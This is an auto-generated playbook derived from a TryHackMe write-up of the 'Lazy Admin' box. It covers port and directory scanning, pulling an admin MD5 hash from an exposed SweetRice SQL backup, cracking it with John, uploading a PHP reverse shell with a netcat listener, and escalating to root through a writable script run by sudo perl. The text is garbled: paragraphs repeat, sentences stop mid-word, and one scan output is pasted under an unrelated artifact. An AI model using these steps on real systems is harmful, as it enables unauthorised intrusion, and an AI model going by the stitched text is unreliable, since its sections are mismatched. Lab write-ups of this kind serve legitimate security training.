# Lazy Admin

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FEA11D6D759674D4`
> Repository: migueltc13/TryHackMe
> Original path: write-ups/level3/Lazy Admin/README.md
> Source: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level3/Lazy%20Admin/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

A quick search about CMS SweetRice let us discover some critical vulnerabilities to exploit. Also is likely possible to search for the default password since the admin is lazy :) However, I decided to do some research myself looking for new ways to get into this machine since searching for "Basic CMS SweetRice" led me to other write-ups from THM users. In this sql file (at /content/inc/mysql_backup/mysql_bakup_20191129023059-1.5.1.sql) we can find the following: A closer look at this discovery lets us know that the admin username is manager and the admin password hash (MD5) is 42f749ade7f9e195bf475f37a44cafcb.

## Concept

A quick search about CMS SweetRice let us discover some critical vulnerabilities to exploit. Also is likely possible to search for the default password since the admin is lazy :) However, I decided to do some research myself looking for new ways to get into this machine since searching for "Basic CMS SweetRice" led me to other write-ups from THM users. In this sql file (at /content/inc/mysql_backup/mysql_bakup_20191129023059-1.5.1.sql) we can find the following: A closer look at this discovery lets us know that the admin username is manager and the admin password hash (MD5) is 42f749ade7f9e195bf475f37a44cafcb.

## Objective

Reproduce the documented solution for Lazy Admin and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- dirb
- Basic CMS SweetRice
- Basic CMS SweetRice (command 2)

## Tools

nmap, gobuster, dirb, netcat, file, john

## Phases

### analysis: nmap

Perform the documented nmap step.

```bash
nmap -A -sC -sV -T4 -p- $IP
```

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-01 16:24 WEST
Nmap scan report for {target_ip}
Host is up (0.091s latency).
Not shown: 65533 closed ports

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 49:7c:f7:41:10:43:73:da:2c:e6:38:95:86:f8:e0:f0 (RSA)
|   256 2f:d7:c4:4c:e8:1b:5a:90:44:df:c0:63:8c:72:ae:55 (ECDSA)
|_  256 61:84:62:27:c6:c3:29:17:dd:27:45:9e:29:cb:90:5e (ED25519)

80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### analysis: dirb

Perform the documented dirb step.

```bash
gobuster -u http://$IP/ -w /usr/share/wordlists/dirb/big.txt
```

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/
[+] Threads      : 10
[+] Wordlist     : /usr/share/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/09/01 16:28:10 Starting gobuster
=====================================================
/.htaccess (Status: 403)
/.htpasswd (Status: 403)
/content (Status: 301)
/server-status (Status: 403)
=====================================================
2023/09/01 16:32:42 Finished
=====================================================

### analysis: Basic CMS SweetRice

A quick search about CMS SweetRice let us discover some critical vulnerabilities to exploit. Also is likely possible to search for the default password since the admin is lazy :) However, I decided to do some research myself looking for new ways to get into this machine since searching for "Basic CMS SweetRice" led me to other write-ups from THM users. In this sql file (at /content/inc/mysql_backup/mysql_bakup_20191129023059-1.5.1.sql) we can find the following: A closer look at this discovery l

```bash
gobuster -u http://$IP/content/ -w /usr/share/wordlists/dirb/big.txt
```

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/content/
[+] Threads      : 10
[+] Wordlist     : /usr/share/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/09/01 16:42:08 Starting gobuster
=====================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/_themes (Status: 301)
/as (Status: 301)
/attachment (Status: 301)
/images (Status: 301)
/inc (Status: 301)
/js (Status: 301)
=====================================================
2023/09/01 16:46:48 Finished
=====================================================
...
"admin\\";s:7:\\"manager\\";s:6:\\"passwd\\";s:32:\\"42f749ade7f9e195bf475f37a44cafcb\\"

### analysis: Basic CMS SweetRice (command 2)

A quick search about CMS SweetRice let us discover some critical vulnerabilities to exploit. Also is likely possible to search for the default password since the admin is lazy :) However, I decided to do some research myself looking for new ways to get into this machine since searching for "Basic CMS SweetRice" led me to other write-ups from THM users. In this sql file (at /content/inc/mysql_backup/mysql_bakup_20191129023059-1.5.1.sql) we can find the following: A closer look at this discovery l

Documented artifact:
14 => 'INSERT INTO `%--%_options` VALUES(\'1\',\'global_setting\',\'a:17:{s:4:\\"name\\";s:25:\\"Lazy Admin&#039;s Website\\";s:6:\\"author\\";s:10:\\"Lazy Admin\\";s:5:\\"title\\";s:0:\\"\\";s:8:\\"keywords\\";s:8:\\"Keywords\\";s:11:\\"description\\";s:11:\\"Description\\";s:5:\\"admin\\";s:7:\\"manager\\";s:6:\\"passwd\\";s:32:\\"42f749ade7f9e195bf475f37a44cafcb\\";s:5:\\"close\\";i:1;s:9:\\"close_tip\\";s:454:\\"Welcome to SweetRice - Thank your for install SweetRice as your website management system.This site is building now , please come late.If you are the webmaster,please go to Dashboard -> General -> Website setting and uncheck the checkbox \\"Site close\\" to open your website.More help at Tip for Basic CMS SweetRice installed\\";s:5:\\"cache\\";i:0;s:13:\\"cache_expired\\";i:0;s:10:\\"user_track\\";i:0;s:11:\\"url_rewrite\\";i:0;s:4:\\"logo\\";s:0:\\"\\";s:5:\\"theme\\";s:0:\\"\\";s:4:\\"lang\\";s:9:\\"en-us.php\\";s:11:\\"admin_email\\";N;}\',\'157502

**Expected:** =====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://{target_ip}/content/
[+] Threads      : 10
[+] Wordlist     : /usr/share/wordlists/dirb/big.txt
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2023/09/01 16:42:08 Starting gobuster
=====================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/_themes (Status: 301)
/as (Status: 301)
/attachment (Status: 301)
/images (Status: 301)
/inc (Status: 301)
/js (Status: 301)
=====================================================
2023/09/01 16:46:48 Finished
=====================================================
...
"admin\\";s:7:\\"manager\\";s:6:\\"passwd\\";s:32:\\"42f749ade7f9e195bf475f37a44cafcb\\"

### analysis: John

Let's use John the Ripper to crack this hash: And like so we can login in /content/as as admin: We can upload this php reverse shell made by pentestmonkey.

```bash
echo "42f749ade7f9e195bf475f37a44cafcb" > hash.txt
john-the-ripper --format=Raw-MD5 hash.txt
```

### analysis: John (command 2)

Let's use John the Ripper to crack this hash: And like so we can login in /content/as as admin: We can upload this php reverse shell made by pentestmonkey.

Documented artifact:
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 128/128 AVX 4x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/snap/john-the-ripper/current/run/password.lst
Enabling duplicate candidate password suppressor
Password123      (?)
1g 0:00:00:00 DONE 2/3 (2023-09-01 17:22) 1.428g/s 7680p/s 7680c/s 7680C/s morena..just4fun
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed.

### exploitation: PHP Reverse Shell

On the attacker machine: Finally, we click on the uploaded php file, and boom we have a reverse shell to the machine: From here we can escalate privileges from www-data to root:

```bash
nc -lvnp 4444
```

### privilege_escalation: PrivEsc

This file isn't writeable but we can read it: We can write to this file allowing us to privEsc to root! Looks like the itguy was also reverse shelling in this machine :P There's no need for us to do the same we can just do the following: And just like so we've root privileges!

```bash
sudo -l
Matching Defaults entries for www-data on THM-Chal:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on THM-Chal:
    (ALL) NOPASSWD: /usr/bin/perl /home/itguy/backup.pl
```

### privilege_escalation: PrivEsc (command 2)

This file isn't writeable but we can read it: We can write to this file allowing us to privEsc to root! Looks like the itguy was also reverse shelling in this machine :P There's no need for us to do the same we can just do the following: And just like so we've root privileges!

```bash
cat /home/itguy/backup.pl
#!/usr/bin/perl

system("sh", "/etc/copy.sh");
```

### privilege_escalation: PrivEsc (command 3)

This file isn't writeable but we can read it: We can write to this file allowing us to privEsc to root! Looks like the itguy was also reverse shelling in this machine :P There's no need for us to do the same we can just do the following: And just like so we've root privileges!

```bash
ls -la /etc/copy.sh
-rw-r--rwx 1 root root 81 Nov 29  2019 /etc/copy.sh
```

### flag_recovery: flags

User flag Root flag

```bash
cat /home/itguy/user.txt
<REDACTED_FLAG>
```

### flag_recovery: flags (command 2)

User flag Root flag

```bash
cat /root/root.txt
<REDACTED_FLAG>
```

## Source

- Repository: `migueltc13/TryHackMe`
- Path: `write-ups/level3/Lazy Admin/README.md`
- Commit: `8fb919cacbb383a53c34f8f3dc20c5e82af2760a`
- URL: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level3/Lazy%20Admin/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
